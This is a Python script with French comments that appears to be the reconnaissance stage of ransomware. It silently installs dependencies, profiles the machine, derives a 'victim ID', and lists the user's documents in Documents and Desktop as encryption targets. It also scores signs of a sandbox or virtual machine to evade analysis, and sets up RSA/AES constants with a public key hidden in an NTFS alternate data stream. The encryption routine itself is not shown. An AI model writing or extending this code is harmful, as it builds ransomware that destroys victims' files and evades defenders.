import os
import sys
import json
import socket
import platform
import subprocess
import hashlib
from pathlib import Path

# ================== Auto-install des dépendances ==================

def ensure_package(pkg_name: str, import_test: str):
    """Installe un paquet avec pip si nécessaire."""
    try:
        __import__(import_test)
        return
    except ImportError:
        pass

    creationflags = 0
    if os.name == "nt":
        creationflags = subprocess.CREATE_NO_WINDOW

    subprocess.check_call(
        [sys.executable, "-m", "pip", "install", pkg_name, "--quiet"],
        creationflags=creationflags
    )

# psutil pour les infos système
ensure_package("psutil", "psutil")
import psutil  # après ensure_package

# pycryptodome pour RSA/AES
ensure_package("pycryptodome", "Crypto")
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.Random import get_random_bytes

# ================== Constantes reconnaissance ==================

DATA_DIR = Path(r"C:\SilentExecData")
LOG_DIR = DATA_DIR / "logs"
TARGETS_FILE = DATA_DIR / "targets.json"
FLAGS_FILE = DATA_DIR / "recon_flags.json"
SYSTEM_FILE = DATA_DIR / "recon_system.json"
VICTIM_FILE = DATA_DIR / "victim_id.txt"

TARGET_DIRS = [
    Path.home() / "Documents",
    Path.home() / "Desktop",
]

TARGET_EXTS = {".txt", ".docx", ".xlsx", ".pdf"}

# ================== Constantes chiffrement ==================

MAGIC = b"MYENC1"
ADS_PATH = r"C:\Users\test\Desktop\calculatrice\cryptage.py:pubkey"

# Longueurs fixes (adapter RSA_KEY_LEN si ta clé publique change)
RSA_KEY_LEN = 256   # 2048 bits -> 256 octets
NONCE_LEN = 16
TAG_LEN = 16

# ================== Fonctions reconnaissance ==================

def ensure_dirs():
    LOG_DIR.mkdir(parents=True, exist_ok=True)

def collect_system_info():
    info = {
        "hostname": socket.gethostname(),
        "user": os.getlogin(),
        "os": platform.platform(),
        "cpu_count": psutil.cpu_count(logical=True),
        "ram_gb": round(psutil.virtual_memory().total / (1024**3), 2),
        "disk_total_gb": round(psutil.disk_usage(str(Path.home().drive)).total / (1024**3), 2),
    }
    with SYSTEM_FILE.open("w", encoding="utf-8") as f:
        json.dump(info, f, indent=2)
    return info

def generate_victim_id(sysinfo):
    base = f"{sysinfo['hostname']}|{sysinfo['user']}|{sysinfo['os']}"
    vid = hashlib.sha256(base.encode()).hexdigest()[:12]
    VICTIM_FILE.write_text(vid, encoding="utf-8")
    return vid

def scan_targets():
    targets = []
    for folder in TARGET_DIRS:
        if not folder.exists():
            continue
        for root, _, files in os.walk(folder):
            for name in files:
                p = Path(root) / name
                if p.suffix.lower() in TARGET_EXTS:
                    targets.append(str(p))

    # On met la liste dans un dict sous la clé "files"
    data = {"files": targets}

    with TARGETS_FILE.open("w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

    return targets

def detect_sandbox(sysinfo):
    suspicious = 0
    if sysinfo["ram_gb"] < 2:
        suspicious += 1
    if sysinfo["cpu_count"] <= 2:
        suspicious += 1
    hn = sysinfo["hostname"].lower()
    if any(x in hn for x in ["vm", "virtual", "lab"]):
        suspicious += 1
    is_sandbox = suspicious >= 2
    flags = {"sandbox_suspect": is_sandbox, "score": suspicious}
    with FLAGS_FILE.open("w", encoding="utf-8") as f:
        json.dump(flags, f, indent=2)
    return is_sandbox

def run_recon():
    ensure_dirs()
    sysinfo = collect_system_info()
    victim_id = generate_victim_id(sysinfo)
    targets = scan_targets()
    sandbox = detect_sandbox(sysinfo)
    return {
        "system": sysinfo,
        "victim_id": victim_id,
        "targets_count": len(targets),
        "sandbox_suspect": sandbox,
    }

# ================== Point d'entrée ==================

if __name__ == "__main__":
    summary = run_recon()
    print(summary)
